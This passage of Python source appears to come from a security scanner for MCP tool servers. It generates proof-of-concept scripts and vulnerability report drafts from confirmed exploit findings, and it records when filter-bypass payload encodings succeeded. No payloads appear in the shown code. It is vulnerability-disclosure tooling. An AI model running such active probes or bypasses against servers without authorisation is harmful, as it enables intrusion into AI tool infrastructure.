        f"        result = await client.call_tool({tool!r}, ARGS)\n"
        '        observed = "\\n".join(b.text for b in result.content if getattr(b, "text", None))\n'
        f'    assert {check}, f"NOT reproduced: proof absent in {{observed[:200]!r}}"\n'
        f'    print("REPRODUCED: {what} in {tool}")\n'
        f'    print("  evidence:", {proof!r})\n\n\nasyncio.run(main())\n'
    )


def to_report_drafts(findings: list[dict[str, Any]], target: Any) -> list[dict[str, Any]]:
    """Turn confirmed exploits into report drafts in the same shape as mcp_core's drafts."""
    label = mcp_core._target_label(target)
    drafts: list[dict[str, Any]] = []
    for f in findings:
        kind, tool, param, payload = f["kind"], f["tool"], f["param"], f["payload"]
        t = {k: v.format(tool=tool, param=param) for k, v in _TEXT[kind].items()}
        sev = _SEVERITY[kind]
        poc_desc = (
            f"1. mcp_connect to {label}\n2. mcp_invoke target_tool=`{tool}` "
            f"arguments={f.get('arguments')}\n3. Observe the proof: {f['proof']!r}"
        )
        drafts.append(
            {
                "title": t["title"],
                "description": t["description"],
                "impact": t["impact"],
                "target": label,
                "technical_analysis": (
                    f"Tool `{tool}`, parameter `{param}`.\nPayload sent: {payload!r}\n"
                    f"Confirmed effect (verbatim from the response or listener):\n"
                    f"{f['proof']!r}\nThis effect cannot be produced by the payload "
                    f"being echoed back; it requires the server to have executed it."
                    + (
                        "\nEscalation note: every tier-1 (canonical) payload for this "
                        "parameter was blocked by some filter; this is a tier-2 bypass "
                        "encoding. The filter stops the obvious form, not the bug."
                        if f.get("tier2")
                        else ""
                    )
                ),
                "poc_description": poc_desc,
                "poc_script_code": _poc_script(target, f),
                "remediation_steps": t["remediation"],
                "endpoint": tool,
                "method": "tools/call",
                **_CVSS[kind],
                "detector_severity": sev,
                "issue_kind": kind,
                "issue_subject": tool,
                "found_by": "active_probe",
            }
        )
    return drafts
